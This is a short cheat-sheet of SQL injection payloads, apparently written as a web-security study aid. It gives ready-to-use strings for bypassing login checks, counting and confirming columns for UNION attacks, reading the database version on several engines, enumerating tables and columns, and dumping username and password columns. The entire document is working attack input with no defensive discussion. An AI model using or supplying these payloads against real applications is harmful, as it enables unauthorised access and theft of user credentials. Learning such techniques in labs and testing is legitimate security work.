# SQL Injection Master Payloads Cheat-Sheet

## 1. Basic & Auth Bypass
- **Retrieve Hidden Data:** `' OR 1=1--`
- **Admin Login Bypass:** `administrator'--`

## 2. UNION Attack Setup
- **Count Columns (ORDER BY):** `' ORDER BY 1--` *(increment until error)*
- **Confirm Columns (NULL):** `' UNION SELECT NULL,NULL--`
- **Find Text Column:** `' UNION SELECT 'a',NULL--`

## 3. Database Version
- **MySQL / MSSQL:** `' UNION SELECT @@version,NULL%23`
- **Oracle:** `' UNION SELECT banner,NULL FROM v$version--`
- **PostgreSQL:** `' UNION SELECT version(),NULL--`

## 4. Database Enumeration (Non-Oracle)
- **List Tables:** `' UNION SELECT table_name, NULL FROM information_schema.tables--`
- **List Columns:** `' UNION SELECT column_name, NULL FROM information_schema.columns WHERE table_name='users_xxxxxx'--`
- **Dump Data (2 Cols):** `' UNION SELECT username_col, password_col FROM users_xxxxxx--`
- **Dump Data (1 Col):** `' UNION SELECT NULL, username||'~'||password FROM users--`
